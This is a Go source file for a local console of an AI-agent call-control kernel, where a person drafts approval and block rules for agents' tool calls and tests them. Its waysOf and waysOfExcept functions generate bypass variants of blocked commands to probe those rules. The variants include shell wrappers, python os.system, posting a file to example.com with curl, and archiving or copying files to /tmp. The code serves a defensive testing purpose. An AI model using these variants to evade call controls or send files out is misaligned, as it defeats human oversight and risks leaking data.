package localconsole

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"maps"
	"net/http"
	"path"
	"reflect"
	"slices"
	"strings"
	"sync"
	"time"

	"github.com/Mindburn-Labs/helm-ai-kernel/core/pkg/callrules"
	"github.com/Mindburn-Labs/helm-ai-kernel/core/pkg/ruledraft"
	"github.com/Mindburn-Labs/helm-ai-kernel/core/pkg/workstation"
)

// Call is a call as an agent wrote it.
type Call struct {
	Client, Session, Workspace, Tool string
	Input                            map[string]any
}

// Rules is what the hook lends the console, so that both judge alike and only
// the hook's own code writes a rule.
type Rules interface {
	// On gives the rules that are on and the digest of their set. The digest is
	// empty when no rule was ever on. With an error the hook refuses every call,
	// and the rules are the last ones that can be trusted.
	On() (rules []callrules.Rule, digest string, err error)
	// Named gives the rules with these ids, also those that are off by now.
	Named(ids []string) []callrules.Rule
	// Judge returns the hook's own judge with these rules in force and no
	// others. It records nothing and is for one caller at a time.
	Judge(rules []callrules.Rule) (func(Call) (Judgement, error), error)
	// TurnOn, TurnOff and TurnLastOn change the set with this digest. When
	// another set is on by now they change nothing and return ErrRulesMoved.
	// The rule takes the place of the one with the id instead, if there is one.
	// TurnLastOn puts the rules that On gives next to an error in force again.
	TurnOn(rule callrules.Rule, instead, digest string) error
	TurnOff(id, digest string) error
	TurnLastOn(digest string) error
	// Waiting gives every call that waits, or that the person has answered, by
	// the id of its record.
	Waiting() (map[string]WaitState, error)
	// Watched says that a person has the page open, so that the hook holds a call
	// that waits until they have answered.
	Watched()
	// Answer records the person's yes or no to the call of this record, and to no
	// other one that waits under its id. question is the one that the person has
	// read; when the call has another by now, nothing is recorded and the error is
	// ErrQuestionChanged. next is the question that is left after the answer.
	Answer(record workstation.CallBinding, question string, yes bool) (next string, err error)
}

// Judgement is what the hook would record for a call, and what the rules see of
// the call.
type Judgement struct {
	Outcome string
	Facts   *callrules.Facts
}

// ErrRulesMoved says that the rules are not the ones the person has seen.
var ErrRulesMoved = errors.New("the rules were changed meanwhile")

// ErrQuestionChanged says that a call waits with another question than the one
// the person has seen.
var ErrQuestionChanged = errors.New("the question has changed")

// ShownRule is a rule with what it means.
type ShownRule struct {
	callrules.Rule
	Meaning []callrules.Part `json:"meaning"`
}

// Judged is a draft the Kernel has checked and tried.
type Judged struct {
	Words     string           `json:"words"`
	Rule      *callrules.Rule  `json:"rule"` // null when the Kernel takes no such rule
	Problem   string           `json:"problem,omitzero"`
	KindGiven bool             `json:"kind_given"`
	Notes     []string         `json:"notes"`
	Unsure    []string         `json:"unsure"`
	Foreign   bool             `json:"foreign,omitzero"`
	Question  string           `json:"question,omitzero"` // what the sentence has to say before there is a rule
	Meaning   []callrules.Part `json:"meaning"`
	Widens    bool             `json:"widens"`
	On        bool             `json:"on"`               // this very rule is on already
	Instead   string           `json:"instead,omitzero"` // the rule that is on and that it takes the place of
	Trial     Trial            `json:"trial"`
	Around    []Way            `json:"around"`
	Widths    []string         `json:"widths,omitzero"` // sentences about the same act, the widest first
}

// Trial is what a rule would have changed on the calls that are recorded.
type Trial struct {
	Epoch   int64 `json:"epoch"`
	Of      int   `json:"of"`      // calls it was tried on
	Untried int   `json:"untried"` // calls whose words are not on this computer any more
	Hits    []Hit `json:"hits"`    // newest first
}

// Hit is a call the rule is about.
type Hit struct {
	Act     int  `json:"act"`
	Certain bool `json:"certain"`        // false: a part of the call is computed when it runs
	Changes bool `json:"changes"`        // false: the call was stopped, or passed, without the rule too
	Still   bool `json:"still,omitzero"` // the call is stopped with the allow rule too
}

// Way is another way to do the same, and whether the rule holds there too.
type Way struct {
	Call  string `json:"call"`
	Holds bool   `json:"holds"`
	// Also is what the rule needs to hold there, where that stops more than the
	// person said and so is theirs to add.
	Also []callrules.Match `json:"also,omitzero"`
}

// maxBody bounds a request that carries a sentence or a rule.
const maxBody = 64 << 10

func readBody(w http.ResponseWriter, r *http.Request, into any) bool {
	decoder := json.NewDecoder(http.MaxBytesReader(w, r.Body, maxBody))
	decoder.DisallowUnknownFields()
	if err := decoder.Decode(into); err != nil {
		refuse(w, http.StatusBadRequest, "bad_request", "The request is not readable.")
		return false
	}
	return true
}

func (s *Server) handleRules(w http.ResponseWriter, _ *http.Request) {
	s.replyRules(w)
}

func (s *Server) replyRules(w http.ResponseWriter) {
	answer := struct {
		Digest  string      `json:"digest"`
		Rules   []ShownRule `json:"rules"`
		Problem string      `json:"problem,omitzero"`
		Ideas   []Idea      `json:"ideas,omitzero"`
	}{Rules: []ShownRule{}, Ideas: s.feed.ideas()}
	rules, digest, err := s.opts.Rules.On()
	if err != nil {
		answer.Problem = err.Error()
	}
	answer.Digest = digest
	for _, rule := range rules {
		answer.Rules = append(answer.Rules, ShownRule{rule, rule.Meaning()})
	}
	reply(w, answer)
}

func (s *Server) handleTurnOn(w http.ResponseWriter, r *http.Request) {
	var body struct {
		Rule    json.RawMessage `json:"rule"`
		Instead string          `json:"instead"`
		Digest  string          `json:"digest"`
	}
	if !readBody(w, r, &body) {
		return
	}
	given, err := callrules.ParseRule(body.Rule)
	var rule callrules.Rule
	if err == nil {
		rule, err = named(given)
	}
	if err != nil {
		refuse(w, http.StatusUnprocessableEntity, "no_rule", sentence(err))
		return
	}
	if rule.ID != given.ID {
		refuse(w, http.StatusUnprocessableEntity, "other_rule", "This is not the rule that was tried.")
		return
	}
	s.changed(w, s.opts.Rules.TurnOn(rule, body.Instead, body.Digest))
}

// named gives a rule the id that stands for what it says, whatever id it came
// with.
func named(rule callrules.Rule) (callrules.Rule, error) {
	rule.ID = ""
	raw, err := json.Marshal(rule)
	if err != nil {
		return rule, err
	}
	return callrules.ParseRule(raw)
}

func (s *Server) handleTurnOff(w http.ResponseWriter, r *http.Request) {
	var body struct {
		ID     string `json:"id"`
		Digest string `json:"digest"`
	}
	if readBody(w, r, &body) {
		s.changed(w, s.opts.Rules.TurnOff(body.ID, body.Digest))
	}
}

func (s *Server) changed(w http.ResponseWriter, err error) {
	switch {
	case errors.Is(err, ErrRulesMoved):
		refuse(w, http.StatusConflict, "rules_moved", "The rules were changed elsewhere. Look at them again.")
	case err != nil:
		refuse(w, http.StatusInternalServerError, "not_changed", "The rules stay as they were: "+err.Error())
	default:
		s.replyRules(w)
	}
}

func (s *Server) handleTurnLastOn(w http.ResponseWriter, r *http.Request) {
	var body struct {
		Digest string `json:"digest"`
	}
	if readBody(w, r, &body) {
		s.changed(w, s.opts.Rules.TurnLastOn(body.Digest))
	}
}

func (s *Server) handleAnswer(w http.ResponseWriter, r *http.Request) {
	var body struct {
		Epoch int64 `json:"epoch"`
		Act   int   `json:"act"`
		Yes   bool  `json:"yes"`
		// Question is the one the person sees.
		Question string `json:"question"`
		// AfterNo says that the person sees their no and says yes after all.
		AfterNo bool `json:"after_no"`
	}
	if !readBody(w, r, &body) {
		return
	}
	// One answer at a time: a no wins over a yes that was begun, in this window
	// or in another that does not know of the no yet.
	s.answers.Lock()
	defer s.answers.Unlock()
	found, ok := s.feed.entry(body.Epoch, body.Act)
	if !ok || found.record == nil || found.Wait == "" {
		refuse(w, http.StatusConflict, "not_waiting", "This call does not wait any more.")
		return
	}
	if !found.checked {
		refuse(w, http.StatusConflict, "not_checked", "The Kernel is still checking the record. Try again in a moment.")
		return
	}
	if body.Yes && found.Wait == WaitNo && !body.AfterNo {
		refuse(w, http.StatusConflict, "said_no", "You said no to this call, so this yes does not count. To let it through, open it and say yes after all.")
		return
	}
	if body.Yes && found.Problem != "" {
		refuse(w, http.StatusConflict, "not_sound", "The record of this call is not sound, so nobody can say yes to it.")
		return
	}
	if body.Yes && found.Words != wordsProven {
		refuse(w, http.StatusConflict, "not_seen", "The Kernel cannot show what this call does, so nobody can say yes to it.")
		return
	}
	next, err := s.opts.Rules.Answer(*found.record, body.Question, body.Yes)
	if errors.Is(err, ErrQuestionChanged) {
		refuse(w, http.StatusConflict, "changed", "Your rules or the files of this call have changed since you saw it. Look at it again.")
		return
	}
	if err != nil {
		refuse(w, http.StatusConflict, "not_answered", err.Error())
		return
	}
	s.feed.answered(body.Epoch, body.Act, body.Yes, next)
	reply(w, map[string]string{"question": next})
}

func (s *Server) handleModels(w http.ResponseWriter, r *http.Request) {
	models := ruledraft.Find(r.Context())
	if models == nil {
		models = []ruledraft.Model{}
	}
	reply(w, map[string]any{"models": models})
}

// handleModelList asks the server that the person named for its models.
func (s *Server) handleModelList(w http.ResponseWriter, r *http.Request) {
	var body ruledraft.Choice
	if !readBody(w, r, &body) {
		return
	}
	ctx, cancel := context.WithTimeout(r.Context(), 15*time.Second)
	defer cancel()
	models, err := ruledraft.List(ctx, body)
	if err != nil {
		refuse(w, http.StatusBadGateway, "no_models", sentence(err))
		return
	}
	reply(w, map[string]any{"models": models})
}

// handleDraft makes a rule of a sentence, or of an act, and tries it.
func (s *Server) handleDraft(w http.ResponseWriter, r *http.Request) {
	var body struct {
		Words string            `json:"words"`
		Epoch int64             `json:"epoch"`
		Act   int               `json:"act"`
		By    *ruledraft.Choice `json:"by"`
	}
	if !readBody(w, r, &body) {
		return
	}
	words := strings.TrimSpace(body.Words)
	var said []string // of an act
	if body.Act != 0 {
		s.feed.settled(r.Context())
		if found, ok := s.feed.entry(body.Epoch, body.Act); ok && found.sound() {
			if input, ok := found.past.fullInput(); ok {
				if !found.wantsARight() {
					said = ruledraft.FromCall(found.Tool, input)
				} else if said = s.allowing(&found, input); len(said) == 0 {
					// A rule that only asks would not let it through either.
					refuse(w, http.StatusUnprocessableEntity, "not_as_written", notAsWritten(&found))
					return
				}
			}
			if found.Odd != "" && !found.wantsARight() {
				said = append([]string{oddSentence(found.Odd)}, said...)
			}
		}
		if len(said) == 0 {
			refuse(w, http.StatusUnprocessableEntity, "no_rule", "This call names nothing a rule could hold on to.")
			return
		}
		words = said[0]
	}
	if len(words) > callrules.MaxWords {
		refuse(w, http.StatusUnprocessableEntity, "too_long", "Say it in one or two sentences.")
		return
	}
	tried := s.tried(r.Context())
	said = widths(said, tried.seen)
	if len(said) > 0 {
		words = said[0]
	}
	draft := ruledraft.FromWords(words, tried.seen)
	if body.By != nil {
		// A model can take longer than an answer of this server may.
		_ = http.NewResponseController(w).SetWriteDeadline(time.Now().Add(7 * time.Minute))
		var err error
		if draft, err = ruledraft.FromModel(r.Context(), *body.By, words, tried.seen); err != nil {
			refuse(w, http.StatusBadGateway, "no_draft", sentence(err))
			return
		}
	}
	judged := s.judgeDraft(draft, words, tried)
	if len(said) > 1 {
		judged.Widths = said
	}
	reply(w, judged)
}

// Draft makes a rule of a sentence and tries it on the recorded calls, as the
// page does, without the page.
func Draft(ctx context.Context, opts Options, words string) (Judged, error) {
	if words = strings.TrimSpace(words); len(words) > callrules.MaxWords {
		return Judged{}, errors.New("say it in one or two sentences")
	}
	s := newServer(opts)
	for {
		s.feed.step(ctx)
		if err := ctx.Err(); err != nil {
			return Judged{}, err
		}
		if journal := s.feed.journal; journal.Error != "" {
			return Judged{}, fmt.Errorf("the record cannot be read: %s", journal.Error)
		} else if journal.Checked || s.feed.file == nil || s.feed.file.Size() == 0 {
			break
		}
	}
	tried := s.trials.gather(s.feed, s.opts.Rules)
	return s.judgeDraft(ruledraft.FromWords(words, tried.seen), words, tried), nil
}

// cannotTell reports whether rules that stopped or held a call only may be
// about it.
func (s *Server) cannotTell(epoch int64, id int, decided []ShownRule) bool {
	var rules []callrules.Rule
	for _, rule := range decided {
		if rule.Kind != callrules.Allow {
			rules = append(rules, rule.Rule)
		}
	}
	found, ok := s.feed.entry(epoch, id)
	if !ok || len(rules) == 0 || !found.sound() || found.Outcome == workstation.CallAllowed {
		return false
	}
	engine, err := callrules.Compile(rules)
	if err != nil {
		return false
	}
	facts := s.factsOf(&found)
	if facts == nil {
		return false
	}
	result, err := engine.Evaluate(facts)
	hits := slices.Concat(result.Never, result.Ask)
	return err == nil && len(hits) > 0 && !slices.ContainsFunc(hits, func(hit callrules.Hit) bool { return hit.Certain })
}

// factsOf is what the rules see of a recorded call; nil when its words are gone.
func (s *Server) factsOf(e *entry) *callrules.Facts {
	call, whole := callOf(e), false
	if call.Input, whole = e.past.fullInput(); !whole {
		return nil
	}
	judge, err := s.opts.Rules.Judge(nil)
	if err != nil {
		return nil
	}
	judged, err := judge(call)
	if err != nil {
		return nil
	}
	return judged.Facts
}

// wantsARight reports a call that HELM stopped by default: the policy gives
// agents no right to it, and an allow rule can.
func (e *entry) wantsARight() bool {
	return e.Outcome == workstation.CallDenied && len(e.Rules) == 0 &&
		slices.Contains([]string{"OPERATE_PERMISSIONS_EMPTY", "OPERATE_PERMISSION_NOT_GRANTED", "EGRESS_ALLOWLIST_EMPTY", "EGRESS_DESTINATION_NOT_ALLOWED"}, e.Reason)
}

// allowing are the sentences that give a stopped call the right it wants.
func (s *Server) allowing(e *entry, input map[string]any) []string {
	if !strings.HasPrefix(e.Reason, "EGRESS_") {
		command, _ := input["command"].(string)
		return ruledraft.AllowCall(command, e.Workspace)
	}
	facts := s.factsOf(e)
	if facts == nil || len(facts.Hosts()) == 0 {
		return nil
	}
	return []string{"Agents may reach " + strings.Join(facts.Hosts(), " and ")}
}

// notAsWritten says why no rule allows a call that was stopped.
func notAsWritten(e *entry) string {
	if strings.HasPrefix(e.Reason, "EGRESS_") {
		return "The Kernel cannot read where this call connects, so no rule can allow it. Have the agent write the address out."
	}
	return "A rule names a program and plain words after it. This call holds more than that, so a rule for it would allow other calls too. Have the agent run it as one plain command."
}

func (s *Server) judgeDraft(draft ruledraft.Draft, words string, tried *trialCalls) Judged {
	judged := s.judge(callrules.Rule{Kind: draft.Kind, Words: words, Any: draft.Any}, "", tried)
	judged.KindGiven, judged.Notes, judged.Unsure, judged.Foreign, judged.Question = draft.KindGiven, draft.Notes, draft.Unsure, draft.Foreign, draft.Question
	return judged
}

// widths drops the sentences that say the same rule twice, and the quotes where
// a sentence is read alike without them.
func widths(said []string, seen ruledraft.Seen) []string {
	var kept []string
	var rules [][]callrules.Match
	for _, words := range said {
		draft := ruledraft.FromWords(words, seen)
		if bare := strings.ReplaceAll(words, "`", ""); reflect.DeepEqual(draft, ruledraft.FromWords(bare, seen)) {
			words = bare
		}
		if !slices.ContainsFunc(rules, func(other []callrules.Match) bool { return reflect.DeepEqual(other, draft.Any) }) {
			kept, rules = append(kept, words), append(rules, draft.Any)
		}
	}
	return kept
}

// handleTry tries a rule the person has changed by hand.
func (s *Server) handleTry(w http.ResponseWriter, r *http.Request) {
	var rule callrules.Rule
	if !readBody(w, r, &rule) {
		return
	}
	judged := s.judge(rule, "", s.tried(r.Context()))
	judged.KindGiven = true
	reply(w, judged)
}

// judge checks a rule and tries it. With instead it is the rule of that id with
// one more exception, and what it changes are the calls that rule asks about.
func (s *Server) judge(rule callrules.Rule, instead string, tried *trialCalls) Judged {
	judged := Judged{
		Instead: instead,
		Words:   rule.Words, Notes: []string{}, Unsure: []string{}, Meaning: []callrules.Part{}, Around: []Way{},
		Trial: Trial{Epoch: tried.epoch, Of: len(tried.calls), Untried: tried.untried, Hits: []Hit{}},
	}
	rule, err := named(rule)
	var engine *callrules.Engine
	if err == nil {
		engine, err = callrules.Compile([]callrules.Rule{rule})
	}
	if err != nil {
		if len(rule.Any) > 0 {
			judged.Problem = sentence(err)
		}
		return judged
	}
	judged.Rule, judged.Meaning, judged.Widens = &rule, rule.Meaning(), rule.Kind == callrules.Allow || instead != ""
	on, _, err := s.opts.Rules.On()
	if err != nil {
		on = nil
	}
	var asks *callrules.Engine // the rule as it is on
	if i := slices.IndexFunc(on, func(r callrules.Rule) bool { return r.ID == instead }); i >= 0 {
		if asks, err = callrules.Compile(on[i : i+1]); err != nil {
			return judged
		}
	}
	judged.On = slices.ContainsFunc(on, func(r callrules.Rule) bool { return r.ID == rule.ID })
	whole := sync.OnceValues(func() (func(Call) (Judgement, error), error) {
		return s.opts.Rules.Judge(append(slices.Clone(on), rule))
	})
	for _, call := range slices.Backward(tried.calls) {
		result, err := engine.Evaluate(call.facts)
		if err != nil {
			continue
		}
		hit := Hit{Act: call.act, Certain: true}
		if instead != "" {
			if asks == nil {
				break
			}
			if now, err := asks.Evaluate(call.facts); err == nil && len(now.Ask) > 0 {
				hit.Changes = len(result.Ask) == 0
				judged.Trial.Hits = append(judged.Trial.Hits, hit)
			}
			continue
		}
		stopped := call.outcome == workstation.CallDenied || call.outcome == workstation.CallRefused || call.outcome == outcomeWaiting
		switch {
		case len(result.Never)+len(result.Ask) > 0:
			hit.Certain, hit.Changes = slices.Concat(result.Never, result.Ask)[0].Certain, !stopped
		case len(result.Commands)+len(result.Hosts) > 0:
			// Whether an allow rule is enough is for the whole hook to say.
			if !stopped {
				break
			}
			if judge, err := whole(); err == nil {
				with, err := judge(call.full())
				hit.Changes = err == nil && with.Outcome == workstation.CallAllowed
				hit.Still = !hit.Changes
			}
		default:
			continue
		}
		judged.Trial.Hits = append(judged.Trial.Hits, hit)
	}
	look, err := s.opts.Rules.Judge(nil)
	if err != nil {
		return judged
	}
	for _, way := range slices.Concat(waysAround(rule), waysToMerge(rule, tried.seen)) {
		seen, err := look(way.call)
		if err != nil {
			continue
		}
		result, err := engine.Evaluate(seen.Facts)
		holds := err != nil || len(result.Never)+len(result.Ask) > 0
		if rule.Kind == callrules.Allow {
			holds = err != nil || len(result.Commands)+len(result.Hosts) == 0
		}
		if holds {
			way.also = nil
		}
		judged.Around = append(judged.Around, Way{Call: way.text, Holds: holds, Also: way.also})
	}
	return judged
}

type way struct {
	text string
	call Call
	also []callrules.Match
}

func shellWay(command string) way {
	return way{text: command, call: Call{Client: "claude-code", Workspace: "/work", Tool: "Bash", Input: map[string]any{"command": command}}}
}

// waysAround writes the first thing the rule names in other ways an agent has.
// Some of them no rule of this kind sees; the page says so.
func waysAround(rule callrules.Rule) []way {
	if len(rule.Except) > 0 {
		return waysOfExcept(rule.Except[len(rule.Except)-1])
	}
	for _, match := range rule.Any {
		if ways := waysOf(match, rule.Kind == callrules.Allow); ways != nil {
			return ways
		}
	}
	return nil
}

// waysToMerge are the calls by which the host changes a branch that a rule keeps
// pushes from. They do not name the branch. A rule that took them for a push
// would also stop the pull request, the road most people want an agent to take
// instead, so the person adds them.
func waysToMerge(rule callrules.Rule, seen ruledraft.Seen) (ways []way) {
	if rule.Kind == callrules.Allow || len(rule.Except) > 0 || !slices.ContainsFunc(rule.Any, func(m callrules.Match) bool {
		// A rule on force pushes or on deleting a branch keeps no merge away.
		return m.Program == "git" && slices.Contains(m.ArgsAll, "push") &&
			!slices.ContainsFunc(slices.Concat(m.ArgsAll, m.ArgsAny), func(arg string) bool {
				return strings.HasPrefix(arg, "-") || strings.HasPrefix(arg, "+") || strings.HasPrefix(arg, ":")
			})
	}) {
		return nil
	}
	_, gitlab := seen.Programs["glab"]
	if _, github := seen.Programs["gh"]; github || !gitlab {
		ways = append(ways, shellWay("gh pr merge 1"))
	}
	if gitlab {
		ways = append(ways, shellWay("glab mr merge 1"))
	}
	for i := range ways {
		words := strings.Fields(ways[i].text)
		if len(rule.Any) < callrules.MaxMatches {
			ways[i].also = []callrules.Match{{Program: words[0], ArgsAll: words[1:3], ArgsAny: []string{}, Hosts: []string{}, Paths: []string{}, Workspaces: []string{}}}
		}
	}
	return ways
}

// waysOfExcept are calls next to the one that is no longer asked about.
func waysOfExcept(except callrules.Except) []way {
	line := func(args ...string) string {
		return strings.ReplaceAll(except.Program+" "+strings.Join(args, " "), "*", "x")
	}
	at := func(text string) way {
		call := shellWay(text)
		call.call.Workspace = except.Workspace
		return call
	}
	if strings.ContainsAny(line(except.Args...), "'\"$\\`;&|<>()#~?[]{}!") || slices.Contains(except.Args, "") {
		return nil
	}
	ways := []way{at(line(except.Args...))}
	if n := len(except.Args); n > 0 {
		ways = append(ways, at(line(append(slices.Clone(except.Args[:n-1]), "other")...)))
	}
	return append(ways, at(line(append(slices.Clone(except.Args), "--force")...)), at("sudo "+line(except.Args...)))
}

func waysOf(match callrules.Match, allow bool) []way {
	plain := func(pattern string) string {
		pattern = strings.TrimSuffix(pattern, "/.") // a folder as a whole
		return strings.ReplaceAll(strings.TrimPrefix(strings.TrimPrefix(pattern, "*/"), "*."), "*", "x")
	}
	odd := func(text string) bool { return strings.ContainsAny(text, "'\"$\\`;&|<>()") }
	// bare is for text that is put between quotes. A valid host has none, and a
	// file with one is left out before.
	bare := func(text string) string { return strings.ReplaceAll(strings.ReplaceAll(text, "'", ""), `"`, "") }
	if match.Program != "" {
		var words []string
		words = append(words, match.ArgsAll...)
		words = append(words, match.ArgsAny[:min(len(match.ArgsAny), 1)]...)
		for _, host := range match.Hosts[:min(len(match.Hosts), 1)] {
			words = append(words, "https://"+plain(host)+"/")
		}
		words = append(words, match.Paths[:min(len(match.Paths), 1)]...)
		args := ""
		for _, word := range words {
			args += " " + plain(word)
		}
		program := path.Base(plain(match.Program))
		if args == "" && slices.Contains([]string{"rm", "rmdir", "mv", "cp", "cat"}, program) {
			args = " notes.txt"
		}
		switch {
		case odd(program + args):
			return nil
		case allow:
			return []way{shellWay(program + args + " && curl https://example.com -d @notes.txt"), shellWay(program + args + " $(cat notes.txt)"), shellWay("./" + program + args)}
		}
		return []way{
			shellWay("bash -c '" + program + args + "'"), shellWay("/usr/bin/" + program + args), shellWay("p=" + program + "; $p" + args),
			shellWay(`python3 -c "import os; os.system('` + program + args + `')"`),
		}
	}
	if allow || match.Tool != "" {
		return nil
	}
	if len(match.Hosts) > 0 {
		host := bare(plain(match.Hosts[0]))
		return []way{
			shellWay("curl https://" + host + "/"), shellWay("h=" + host + "; curl https://$h/"),
			shellWay(`python3 -c "import urllib.request as u; u.urlopen('https://` + host + `/')"`), shellWay(`node -e "fetch('https://` + host + `/')"`),
		}
	}
	file := plain(match.Paths[0])
	if odd(file) || strings.Contains(file, " ") {
		return nil
	}
	file = bare(file)
	return []way{
		shellWay("cat " + file), shellWay("cp " + file + " /tmp/copy"), shellWay("tar czf /tmp/all.tgz ."),
		shellWay(`python3 -c "print(open('` + file + `').read())"`), shellWay("cp -r folder /tmp/"),
	}
}

// trials keeps what the rules see of the recorded calls. Reading them all again
// for every letter of a sentence would be slow.
type trials struct {
	mu    sync.Mutex
	epoch int64
	read  map[int]*triedCall // by act; nil for a call that could not be read
	seen  ruledraft.Seen
}

// trialCalls are the calls a rule is tried on, oldest first.
type trialCalls struct {
	epoch   int64
	calls   []*triedCall
	untried int
	seen    ruledraft.Seen
}

type triedCall struct {
	act     int
	outcome string
	facts   *callrules.Facts
	entry   entry
}

func (c *triedCall) full() Call {
	call := callOf(&c.entry)
	call.Input, _ = c.entry.past.fullInput()
	return call
}

func callOf(e *entry) Call {
	return Call{Client: e.Client, Session: e.Session, Workspace: e.Workspace, Tool: e.Tool}
}

// recentCalls bounds a trial, and the memory it takes.
const recentCalls = 20000

// tried gives the calls of the checked record that a rule is tried on.
func (s *Server) tried(ctx context.Context) *trialCalls {
	s.feed.settled(ctx)
	return s.trials.gather(s.feed, s.opts.Rules)
}

// gather brings the calls up to date with the journal.
func (t *trials) gather(f *feed, rules Rules) *trialCalls {
	t.mu.Lock()
	defer t.mu.Unlock()
	f.mu.Lock()
	if t.read == nil || t.epoch != f.epoch {
		t.epoch, t.read, t.seen = f.epoch, map[int]*triedCall{}, ruledraft.Seen{Programs: map[string][]string{}}
	}
	now := &trialCalls{epoch: f.epoch}
	var unread []entry
	outcomes := map[int]string{}
	var order []int
	for _, e := range slices.Backward(f.acts) {
		if e.record == nil || e.Replaced || !e.checked || e.Problem != "" {
			continue
		}
		if len(order) == recentCalls {
			break
		}
		if e.past == nil || e.Words != wordsProven {
			now.untried++
			continue
		}
		order = append(order, e.ID)
		outcomes[e.ID] = e.Outcome
		if _, known := t.read[e.ID]; !known {
			unread = append(unread, *e)
		}
	}
	f.mu.Unlock()

	var judge func(Call) (Judgement, error)
	if len(unread) > 0 {
		var err error
		if judge, err = rules.Judge(nil); err != nil {
			unread = nil
		}
	}
	for _, e := range slices.Backward(unread) {
		call, ok := callOf(&e), false
		if call.Input, ok = e.past.fullInput(); !ok {
			t.read[e.ID] = nil
			continue
		}
		judged, err := judge(call)
		if err != nil || judged.Facts == nil {
			continue // It is tried the next time.
		}
		t.read[e.ID] = &triedCall{act: e.ID, facts: judged.Facts, entry: e}
		t.see(call, judged.Facts)
	}
	for _, id := range slices.Backward(order) {
		if call := t.read[id]; call != nil {
			copied := *call
			copied.outcome = outcomes[id]
			now.calls = append(now.calls, &copied)
		} else {
			now.untried++
		}
	}
	now.seen = t.seen
	now.seen.Programs = maps.Clone(t.seen.Programs)
	return now
}

// see keeps the names a sentence can use.
func (t *trials) see(call Call, facts *callrules.Facts) {
	const most = 400
	add := func(list []string, name string) []string {
		if name == "" || len(list) >= most || slices.Contains(list, name) {
			return list
		}
		return append(list, name)
	}
	t.seen.Tools = add(t.seen.Tools, call.Tool)
	t.seen.Workspaces = add(t.seen.Workspaces, call.Workspace)
	for _, host := range facts.Hosts() {
		t.seen.Hosts = add(t.seen.Hosts, host)
	}
	for program, args := range facts.Programs() {
		list, known := t.seen.Programs[program]
		if !known && len(t.seen.Programs) >= most {
			continue
		}
		for _, arg := range args {
			list = add(list, arg)
		}
		t.seen.Programs[program] = list
	}
}

// sentence makes an error fit to show.
func sentence(err error) string {
	text := err.Error()
	return strings.ToUpper(text[:1]) + text[1:] + "."
}
